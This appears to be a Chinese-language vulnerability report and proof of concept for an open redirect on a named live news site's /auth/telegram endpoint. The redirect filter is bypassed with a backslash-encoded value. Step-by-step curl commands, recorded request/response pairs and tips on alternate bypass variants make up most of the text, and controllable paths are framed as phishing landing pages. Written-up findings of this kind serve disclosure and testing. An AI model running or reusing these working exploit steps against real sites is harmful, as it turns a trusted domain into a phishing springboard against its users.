# southeastasiannews.com /auth/telegram 开放重定向（反斜杠归一化绕过站内路径校验）

## 原理
`GET /auth/telegram?redirect=` 只拦截"看起来是外站"的值（`https://evil...` 会被丢弃并回落站内），
但对 `/\<host>`（URL 编码 `%2F%5C`）不做规范化：服务端/URL 解析器把反斜杠 `\` 当作斜杠 `/`，
`/\<host>` 等价于 `//<host>`（协议相对 URL），最终 303 Location 直接跳出站外，
且跳转目标的路径与查询串均可控。攻击者可借受信任域名做钓鱼跳板。

## 前置条件
- 无需登录/任何凭据，仅需能 HTTPS 访问目标；
- 验证时用正常 DNS 解析的 HTTPS（不要 --resolve 伪造），否则结论不可比。

## 复现（照着敲）

# 0) 对照：显式外部 URL 被服务端丢弃并回落站内 —— 证明 redirect 过滤存在
curl -s -o /dev/null -D- "https://southeastasiannews.com/auth/telegram?redirect=https://evil.example.com/"
# 期望：HTTP/2 303  location: https://southeastasiannews.com/?login=failed   ← 未跳外站

# 1) 绕过：反斜杠变体（%5C = \），归一化后等价 //example.com
curl -s -o /dev/null -D- "https://southeastasiannews.com/auth/telegram?redirect=%2F%5Cexample.com"
# 判定成立：HTTP/2 303  location: https://example.com/?login=failed

# 2) 目标路径可控（定向钓鱼落地页）
curl -s -o /dev/null -D- "https://southeastasiannews.com/auth/telegram?redirect=%2F%5Cexample.com%2Fphish"
# 期望：location: https://example.com/phish?login=failed

# 3) 查询串可控
curl -s -o /dev/null -D- "https://southeastasiannews.com/auth/telegram?redirect=%2F%5Cexample.com%3Fx%3D1"
# 期望：location: https://example.com/?x=1&login=failed

# 4) 终态确认：跟随 303 后确实落到外部站点并取回 200
curl -sL -o /dev/null -w 'http_code=%{http_code}\nurl_effective=%{url_effective}\n' \
  "https://southeastasiannews.com/auth/telegram?redirect=%2F%5Cexample.com"
# 期望：http_code=200  url_effective=https://example.com/?login=failed

## 原始请求/响应对（2026-11-04 实测留档）

GET /auth/telegram?redirect=https://evil.example.com/ HTTP/2
Host: southeastasiannews.com
→ HTTP/2 303; location: https://southeastasiannews.com/?login=failed   （对照：外站被拦）

GET /auth/telegram?redirect=%2F%5Cexample.com HTTP/2
Host: southeastasiannews.com
→ HTTP/2 303; location: https://example.com/?login=failed             （绕过成立）

GET /auth/telegram?redirect=%2F%5Cexample.com%2Fphish HTTP/2
→ HTTP/2 303; location: https://example.com/phish?login=failed        （路径可控）

curl -L https://southeastasiannews.com/auth/telegram?redirect=%2F%5Cexample.com
→ http_code=200; url_effective=https://example.com/?login=failed      （跟跳确认）

原始头部存档：i2301/tg_openredirect_evidence.txt；跟跳结果：i2301/tg_openredirect_follow.txt

## 失败时的常见原因
- 目标已修复：%5C 变体也回落站内（说明加了反斜杠归一化/白名单前缀匹配），不要硬凑变体；
- 用了 --resolve 或本地 hosts 伪造解析：本验证要求真实 DNS + HTTPS，伪造解析会得到不可比结果；
- 出口代理/CDN 在中间重写了 Location：对比带/不带代理的原始响应头再下结论；
- 一些实现只校验前缀 `/`：`/\<host>` 与 `//<host>`、`/%2F%2F<host>` 是同一类归一化绕过面，可依次试。